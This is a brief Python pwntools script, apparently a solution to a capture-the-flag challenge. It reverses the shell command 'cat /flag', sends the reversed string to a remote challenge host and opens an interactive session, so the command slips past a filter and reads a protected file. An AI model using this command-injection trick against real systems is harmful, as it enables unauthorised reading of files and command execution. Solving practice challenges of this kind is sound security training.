from pwn import *
context(log_level = 'debug')
a = "cat /flag"
s = list(a)
n = len(s)
for i in range(len(s) // 2):
    t = s[i]
    s[i] = s[n - i - 1]
    s[n - i - 1] = t

print(''.join(s))

q = remote('node4.anna.nssnode.cn', 28577)
q.sendline(b'galf/ tac')
q.interactive()